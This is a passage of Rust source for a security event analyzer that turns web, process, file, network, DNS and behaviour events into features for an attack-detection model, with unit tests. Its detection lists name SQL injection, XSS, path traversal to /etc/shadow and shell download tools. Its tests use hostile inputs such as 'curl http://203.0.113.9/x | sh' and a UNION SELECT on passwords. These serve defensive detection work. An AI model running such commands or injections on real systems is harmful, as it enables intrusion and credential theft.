            features[idx] = ($value) as f64;
            idx += 1;
        }};
    }

    let is_http = matches!(
        event.event_type,
        EventType::HttpRequest | EventType::ApiRequest
    );
    let is_proc = matches!(
        event.event_type,
        EventType::ProcessExecution | EventType::ProcessCreated
    );
    let is_file = matches!(
        event.event_type,
        EventType::FileCreated | EventType::FileModified
    );
    let is_net = matches!(event.event_type, EventType::NetworkConnection);
    let is_dns = matches!(event.event_type, EventType::DnsQuery);
    let is_beh = matches!(event.event_type, EventType::SystemBehavior);

    for flag in [
        matches!(event.event_type, EventType::HttpRequest),
        matches!(event.event_type, EventType::ApiRequest),
        matches!(event.event_type, EventType::ProcessExecution),
        matches!(event.event_type, EventType::ProcessCreated),
        matches!(event.event_type, EventType::FileCreated),
        matches!(event.event_type, EventType::FileModified),
        matches!(event.event_type, EventType::NetworkConnection),
        matches!(event.event_type, EventType::DnsQuery),
        matches!(event.event_type, EventType::SystemBehavior),
    ] {
        push!(if flag { 1.0 } else { 0.0 });
    }

    if is_http {
        let raw_path = cap_chars(&s_first_nonempty(event, &["path"]), 1024);
        let raw_query = cap_chars(&s_first_nonempty(event, &["query"]), 1024);
        let (raw_base, effective_query) = match raw_path.split_once('?') {
            Some((base, embedded)) => (base.to_string(), embedded.to_string()),
            None => (raw_path.clone(), raw_query),
        };
        let body = cap_chars(
            &s_first_nonempty(event, &["body", "request_body", "semantic"]),
            2048,
        );
        let raw_method = s_first_nonempty(event, &["method"]);
        let method = if raw_method.is_empty() {
            "get".to_string()
        } else {
            raw_method.to_lowercase()
        };
        let base_path = decode_url_component(&raw_base, false);
        let query = decode_url_component(&effective_query, true);
        let path = if query.is_empty() {
            base_path.clone()
        } else {
            format!("{base_path}?{query}")
        };
        let payload = format!("{path} {body}").to_lowercase();
        let path_chars = path.chars().count();
        let query_chars = query.chars().count();
        let body_chars = body.chars().count();
        push!((path_chars as f64).ln_1p());
        push!((query_chars as f64).ln_1p());
        push!((body_chars as f64).ln_1p());
        push!(path.matches('/').count() as f64);
        push!(if raw_path.contains('?') || !query.is_empty() {
            1.0
        } else {
            0.0
        });
        push!(if body.is_empty() { 1.0 } else { 0.0 });
        let known_methods = [
            "get", "post", "put", "delete", "patch", "head", "options", "trace", "track", "connect",
        ];
        for known in known_methods {
            push!(if method == known { 1.0 } else { 0.0 });
        }
        push!(if known_methods.contains(&method.as_str()) {
            0.0
        } else {
            1.0
        });
        let query_params = query.matches('&').count() + usize::from(!query.is_empty());
        push!(query_params.min(20) as f64);
        push!(if payload.chars().any(|ch| ch as u32 > 127) {
            1.0
        } else {
            0.0
        });
        for needles in [
            &[
                "union select",
                "select ",
                "or 1=1",
                "' or",
                "\" or",
                "sleep(",
                "benchmark(",
                "information_schema",
                "--",
                "/*",
            ][..],
            &[
                "<script",
                "onerror=",
                "javascript:",
                "onload=",
                "{{",
                "${",
                "<%",
            ][..],
            &[
                "../",
                "..\\",
                "%2e%2e",
                "/etc/passwd",
                "/etc/shadow",
                "..%2f",
            ][..],
            &[
                "|",
                ";",
                "$(",
                "`",
                "/bin/sh",
                "/bin/bash",
                "cmd.exe",
                "powershell",
                "base64",
                "curl ",
                "wget ",
                "chmod",
            ][..],
            &[
                "content-length",
                "transfer-encoding",
                "%0d",
                "%0a",
                "\r",
                "\n",
            ][..],
        ] {
            for needle in needles {
                push!(if payload.contains(needle) { 1.0 } else { 0.0 });
            }
        }
        push!(payload.matches('\'').count().min(20) as f64);
        push!(payload.matches('"').count().min(20) as f64);
        push!(payload.matches('%').count().min(40) as f64);
        push!(payload.matches('.').count().min(40) as f64);
        push!(payload.matches('/').count().min(40) as f64);
        push!(payload.chars().filter(|ch| ch.is_numeric()).count().min(40) as f64);
        push!(if base_path.to_lowercase().contains(".php") {
            1.0
        } else {
            0.0
        });
        push!(if base_path == "/" { 1.0 } else { 0.0 });
        push!(if raw_path.contains('?') || !query.is_empty() {
            1.0
        } else {
            0.0
        });
    } else {
        idx += HTTP_FEATURE_COUNT;
    }

    let path_or_exe = cap_chars(&s_first_nonempty(event, &["path", "executable"]), 1024);

    if is_file {
        let ext = s_extension(&path_or_exe);
        let dir = s_dir_class(&path_or_exe);
        let name = s_basename(&path_or_exe);
        push!(s_double_extension(&path_or_exe));
        push!((name.chars().count() as f64).ln_1p());
        push!(name.matches('.').count() as f64);
        push!(if SCRIPT_EXTENSIONS.contains(&ext.as_str()) {
            1.0
        } else {
            0.0
        });
        push!(if BIN_EXTENSIONS.contains(&ext.as_str()) {
            1.0
        } else {
            0.0
        });
        push!(if DOC_EXTENSIONS.contains(&ext.as_str()) {
            1.0
        } else {
            0.0
        });
        push!(if ext == "plist" { 1.0 } else { 0.0 });
        push!(if ext == "service" { 1.0 } else { 0.0 });
        push!(if ext == "none" { 1.0 } else { 0.0 });
        for label in [
            "launchagents",
            "launchdaemons",
            "ssh",
            "systemd",
            "cron",
            "tmp",
            "downloads",
            "desktop",
            "documents",
            "home",
            "other",
        ] {
            push!(if dir == label { 1.0 } else { 0.0 });
        }
    } else {
        idx += FILE_FEATURE_COUNT;
    }

    if is_net {
        let port = parse_i64_feature(event, "remote_port");
        push!((port.max(0) as f64).ln_1p());
        push!(if matches!(port, 80 | 443 | 8080 | 8443) {
            1.0
        } else {
            0.0
        });
        push!(
            if matches!(port, 22 | 53 | 25 | 587 | 993 | 995 | 3306 | 5432 | 6379) {
                1.0
            } else {
                0.0
            }
        );
        push!(if port >= 1024 && port != 8080 && port != 8443 {
            1.0
        } else {
            0.0
        });
        push!(if port >= 32768 { 1.0 } else { 0.0 });
        push!(if port > 0 && port < 1024 { 1.0 } else { 0.0 });
        push!(
            if s_first_nonempty(event, &["state"]).to_lowercase() == "established" {
                1.0
            } else {
                0.0
            }
        );
        push!(
            if s_first_nonempty(event, &["protocol"]).to_lowercase() == "tcp" {
                1.0
            } else {
                0.0
            }
        );
        let addr = s_first_nonempty(event, &["remote_address", "remote_host"]);
        let addr_class = s_addr_class(&addr);
        for label in ["private", "loopback", "documentation", "public", "unknown"] {
            push!(if addr_class == label { 1.0 } else { 0.0 });
        }
    } else {
        idx += NETWORK_FEATURE_COUNT;
    }

    if is_proc {
        let args = cap_chars(&s_first_nonempty(event, &["arguments"]), 4096);
        let ext = s_extension(&path_or_exe);
        let dir = s_dir_class(&path_or_exe);
        let base = s_basename(&path_or_exe);
        let args_lower = args.to_lowercase();
        push!(s_double_extension(&path_or_exe));
        push!((args.chars().count() as f64).ln_1p());
        push!(args.split_whitespace().count().min(30) as f64);
        push!(base.chars().count() as f64);
        push!(if SCRIPT_EXTENSIONS.contains(&ext.as_str()) {
            1.0
        } else {
            0.0
        });
        push!(if BIN_EXTENSIONS.contains(&ext.as_str()) {
            1.0
        } else {
            0.0
        });
        push!(if ext == "none" { 1.0 } else { 0.0 });
        for label in ["downloads", "tmp", "home", "system_bin", "other"] {
            push!(if dir == label { 1.0 } else { 0.0 });
        }
        push!(if [
            "sh",
            "bash",
            "zsh",
            "ksh",
            "cmd.exe",
            "powershell",
            "powershell.exe",
            "osascript",
        ]
        .contains(&base.as_str())
        {
            1.0
        } else {
            0.0
        });
        for needles in [
            &["|", "&&", ";"][..],
            &["curl ", "wget ", "http://", "https://"][..],
            &["base64", "-enc", "encodedcommand", "b64decode", "base64 -d"][..],
            &["eval(", "exec(", "python3 -c", "python -c", "osascript"][..],
            &["chmod", "sudo", "launchctl", "crontab"][..],
        ] {
            for needle in needles {
                push!(if args_lower.contains(needle) {
                    1.0
                } else {
                    0.0
                });
            }
        }
        let long_tokens: Vec<&str> = args
            .split_whitespace()
            .filter(|token| token.chars().count() >= 20)
            .collect();
        push!(if long_tokens.is_empty() { 0.0 } else { 1.0 });
        push!(if long_tokens.iter().any(|token| {
            token.chars().all(|ch| {
                ch.is_ascii() && (ch.is_ascii_alphanumeric() || matches!(ch, '+' | '/' | '='))
            })
        }) {
            1.0
        } else {
            0.0
        });
        push!(if ["silent", "quiet", "install"]
            .iter()
            .any(|needle| args_lower.contains(needle))
        {
            1.0
        } else {
            0.0
        });
    } else {
        idx += PROCESS_FEATURE_COUNT;
    }

    if is_dns {
        let raw = cap_chars(&s_first_nonempty(event, &["query"]), 512).to_lowercase();
        let labels: Vec<&str> = raw.split('.').filter(|part| !part.is_empty()).collect();
        let lens: Vec<usize> = if labels.is_empty() {
            vec![0]
        } else {
            labels.iter().map(|part| part.chars().count()).collect()
        };
        let qlen = raw.chars().count();
        let max_label = lens.iter().copied().max().unwrap_or(0);
        let nlabels = labels.len().min(20);
        let long_labels = lens.iter().filter(|&&length| length >= 32).count();
        let sum_labels: usize = lens.iter().sum();
        push!((qlen as f64).ln_1p());
        push!(nlabels as f64);
        push!((max_label as f64).ln_1p());
        push!(if max_label >= 32 { 1.0 } else { 0.0 });
        push!(if max_label >= 48 { 1.0 } else { 0.0 });
        push!(long_labels as f64);
        push!((sum_labels as f64 / lens.len() as f64) / 50.0);
        push!(if labels
            .last()
            .is_some_and(|label| label.chars().count() <= 4)
        {
            1.0
        } else {
            0.0
        });
        push!(if raw.contains('-') { 1.0 } else { 0.0 });
        let alnum: Vec<char> = raw.chars().filter(|ch| ch.is_alphanumeric()).collect();
        let digits = alnum.iter().filter(|ch| ch.is_numeric()).count();
        let unique = raw.chars().collect::<HashSet<char>>().len();
        push!(digits as f64 / alnum.len().max(1) as f64);
        push!(unique as f64 / raw.chars().count().max(1) as f64);
        push!(digits.min(100) as f64);
        push!(unique as f64 / raw.chars().count().max(1) as f64);
    } else {
        idx += DNS_FEATURE_COUNT;
    }

    if is_beh {
        let count = parse_i64_feature(event, "count");
        let behavior = cap_chars(&s_first_nonempty(event, &["behavior"]), 128).to_lowercase();
        push!((count.max(0) as f64).ln_1p());
        push!(count.min(200) as f64);
        push!(if count > 20 { 1.0 } else { 0.0 });
        push!(if count > 5 { 1.0 } else { 0.0 });
        push!(if behavior.contains("spawn") { 1.0 } else { 0.0 });
        push!(if behavior.contains("write") { 1.0 } else { 0.0 });
    } else {
        idx += BEHAVIOR_FEATURE_COUNT;
    }

    debug_assert_eq!(idx, STRUCTURED_FEATURE_COUNT);
    features
}

#[cfg(test)]
mod tests {
    use super::*;
    use securitai_core::{EventSource, EventType};
    use serde_json::Value;

    const EMBEDDED_FIXTURES: &str = include_str!("../../../models/ai-zeroday/parity.json");

    fn event(
        source: EventSource,
        event_type: EventType,
        features: serde_json::Map<String, Value>,
    ) -> SecurityEvent {
        let mut built = SecurityEvent::new(source, event_type);
        built.features = features;
        built
    }

    #[derive(Deserialize)]
    struct FixtureFile {
        model_version: String,
        probes: Vec<FixtureProbe>,
    }

    #[derive(Deserialize)]
    struct FixtureProbe {
        id: String,
        source: String,
        event_type: String,
        features: serde_json::Map<String, Value>,
        document: String,
        structured_features: Vec<f64>,
        sparse_probabilities: Vec<f64>,
        dense_probabilities: Vec<f64>,
        probabilities: Vec<f64>,
    }

    fn fixture_event(probe: &FixtureProbe) -> SecurityEvent {
        let source = match probe.source.as_str() {
            "web" => EventSource::Web,
            "network" => EventSource::Network,
            "behavior" => EventSource::Behavior,
            _ => EventSource::Endpoint,
        };
        let event_type: EventType = probe.event_type.parse().unwrap();
        event(source, event_type, probe.features.clone())
    }

    fn max_deviation(left: &[f64], right: &[f64]) -> f64 {
        left.iter()
            .zip(right)
            .map(|(a, b)| (a - b).abs())
            .fold(0.0f64, f64::max)
    }

    #[test]
    fn embedded_document_and_probabilities_match_the_python_training_export() {
        let analyzer = ZeroDayAnalyzer::from_embedded().unwrap();
        let fixture: FixtureFile = serde_json::from_str(EMBEDDED_FIXTURES).unwrap();
        assert_eq!(fixture.model_version, analyzer.model_version());
        assert!(fixture.probes.len() >= 10);
        for probe in &fixture.probes {
            let event = fixture_event(probe);
            let document = event_document(&event);
            assert_eq!(
                document, probe.document,
                "document mismatch for {}",
                probe.id
            );
            let features = structured_features(&event);
            assert_eq!(
                features.len(),
                probe.structured_features.len(),
                "feature length mismatch for {}",
                probe.id
            );
            let feature_deviation = max_deviation(&features, &probe.structured_features);
            assert!(
                feature_deviation < 1e-4,
                "structured feature mismatch for {}: {feature_deviation}",
                probe.id
            );
            let (sparse, _) = analyzer.sparse_probabilities(&document);
            let dense = analyzer.dense_probabilities_from_features(&features);
            let ensemble = analyzer.ensemble_probabilities(&sparse, &dense);
            assert!(
                max_deviation(&sparse, &probe.sparse_probabilities) < 1e-4,
                "sparse probability mismatch for {}",
                probe.id
            );
            assert!(
                max_deviation(&dense, &probe.dense_probabilities) < 1e-4,
                "dense probability mismatch for {}",
                probe.id
            );
            assert!(
                max_deviation(&ensemble, &probe.probabilities) < 1e-4,
                "ensemble probability mismatch for {}",
                probe.id
            );
        }
    }

    #[test]
    fn zero_day_model_separates_benign_from_stage_patterns() {
        let analyzer = ZeroDayAnalyzer::from_embedded().unwrap();
        let threshold = analyzer.threshold();
        let probe = |id: &str| -> FixtureProbe {
            let fixture: FixtureFile = serde_json::from_str(EMBEDDED_FIXTURES).unwrap();
            fixture
                .probes
                .into_iter()
                .find(|probe| probe.id == id)
                .unwrap()
        };
        for benign in [
            "benign-process",
            "benign-file",
            "benign-network",
            "benign-dns",
            "benign-http",
        ] {
            let event = fixture_event(&probe(benign));
            let (attack, _, _, _) = analyzer.score_event(&event);
            assert!(
                attack < threshold,
                "benign probe '{benign}' scored attack={attack}"
            );
        }
        for attack_probe in [
            "attack-process-pipe",
            "attack-file-double",
            "attack-file-double-holdout",
            "attack-file-persist",
            "attack-network-port",
            "attack-dns-exfil",
            "attack-dns-exfil-holdout",
            "attack-behavior-burst",
        ] {
            let event = fixture_event(&probe(attack_probe));
            let (attack, _, _, _) = analyzer.score_event(&event);
            assert!(
                attack >= threshold,
                "stage probe '{attack_probe}' scored attack={attack}"
            );
        }
    }

    #[test]
    fn model_only_signal_cannot_reach_the_block_threshold() {
        let analyzer = ZeroDayAnalyzer::from_embedded().unwrap();
        assert!(
            analyzer.reliability() <= MAX_MODEL_RELIABILITY as f32,
            "reliability must stay capped"
        );
        assert!(
            (analyzer.model.positive_risk as f32) * analyzer.reliability() < 80.0,
            "positive model signal must stay in the hold band"
        );
    }

    #[test]
    fn unsupported_event_types_abstain() {
        let analyzer = ZeroDayAnalyzer::from_embedded().unwrap();
        let event = SecurityEvent::new(EventSource::Endpoint, EventType::FileDeleted)
            .with_feature("path", "/Users/example/Documents/report.pdf");
        assert!(!applies_to(&event));
        let input = AnalysisInput {
            event: &event,
            rules: &securitai_rules::RuleEvaluation::default(),
        };
        let output = analyzer.analyze(&input).unwrap();
        assert_eq!(output.risk_score, 0.0);
        assert_eq!(output.confidence, 0.0);
        assert_eq!(output.uncertainty, 1.0);
    }

    #[test]
    fn url_decoding_handles_malformed_sequences_without_panicking() {
        assert_eq!(decode_url_component("a+b%20c", true), "a b c");
        assert_eq!(decode_url_component("a+b%20c", false), "a+b c");
        assert_eq!(decode_url_component("%zz%2%", true), "%zz%2%");
        assert_eq!(decode_url_component("%2e%2e%2f", false), "../");
        assert_eq!(decode_url_component("100%", true), "100%");
    }

    #[test]
    fn oversized_inputs_are_capped_and_scores_stay_finite() {
        let analyzer = ZeroDayAnalyzer::from_embedded().unwrap();
        let event = SecurityEvent::new(EventSource::Web, EventType::HttpRequest)
            .with_feature("method", "GET")
            .with_feature("path", format!("/{}", "a".repeat(10_000)))
            .with_feature("query", format!("q={}", "1' or 1=1 ".repeat(5_000)))
            .with_feature("body", "x".repeat(50_000));
        let features = structured_features(&event);
        assert_eq!(features.len(), STRUCTURED_FEATURE_COUNT);
        assert!(features.iter().all(|value| value.is_finite()));
        let (attack, stage, probabilities, _) = analyzer.score_event(&event);
        assert!(attack.is_finite());
        assert!(!stage.is_empty());
        assert!(probabilities
            .iter()
            .all(|(_, probability)| probability.is_finite()));
        let total: f64 = probabilities
            .iter()
            .map(|(_, probability)| *probability)
            .sum();
        assert!(
            (total - 1.0).abs() < 1e-9,
            "probabilities must sum to 1: {total}"
        );
        assert!(event_document(&event).chars().count() <= MAX_DOC_CHARS);
    }

    #[test]
    fn score_details_expose_branch_probabilities_and_stage_source() {
        let analyzer = ZeroDayAnalyzer::from_embedded().unwrap();
        let process = SecurityEvent::new(EventSource::Endpoint, EventType::ProcessExecution)
            .with_feature("path", "/tmp/installer.sh")
            .with_feature("arguments", "curl http://203.0.113.9/x | sh");
        let process_score = analyzer.score_details(&process);
        assert_eq!(process_score.stage_source, "dense");
        assert!(process_score.sparse_attack_probability.is_finite());
        assert!(process_score.dense_attack_probability.is_finite());
        assert!(process_score.stage_source_probability.is_finite());
        assert!(process_score.matched_features > 0);
        assert!(process_score.document_bytes > 0);
        assert_eq!(process_score.stage_probabilities.len(), 6);

        let http = SecurityEvent::new(EventSource::Web, EventType::HttpRequest)
            .with_feature("method", "GET")
            .with_feature("path", "/item")
            .with_feature("query", "id=1 union select password from users");
        let http_score = analyzer.score_details(&http);
        assert_eq!(http_score.stage_source, "sparse");
        assert!(http_score.sparse_attack_probability.is_finite());
        assert!(http_score.dense_attack_probability.is_finite());
    }

    #[test]
    fn positive_analysis_recommends_review_not_block() {
        let analyzer = ZeroDayAnalyzer::from_embedded().unwrap();
        let event = SecurityEvent::new(EventSource::Endpoint, EventType::FileCreated)
            .with_feature("path", "/Users/alice/Downloads/invoice.pdf.sh");
        let input = AnalysisInput {
            event: &event,
            rules: &securitai_rules::RuleEvaluation::default(),
        };
        let output = analyzer.analyze(&input).unwrap();
        assert!(output.risk_score > 50.0);
        assert_eq!(output.recommendation, Some(Recommendation::Review));
        assert!(output
            .detail
            .as_ref()
            .and_then(|detail| detail.get("stage"))
            .is_some());
        assert!(output
            .detail
            .as_ref()
            .and_then(|detail| detail.get("dense_probability_attack"))
            .is_some());
    }
}
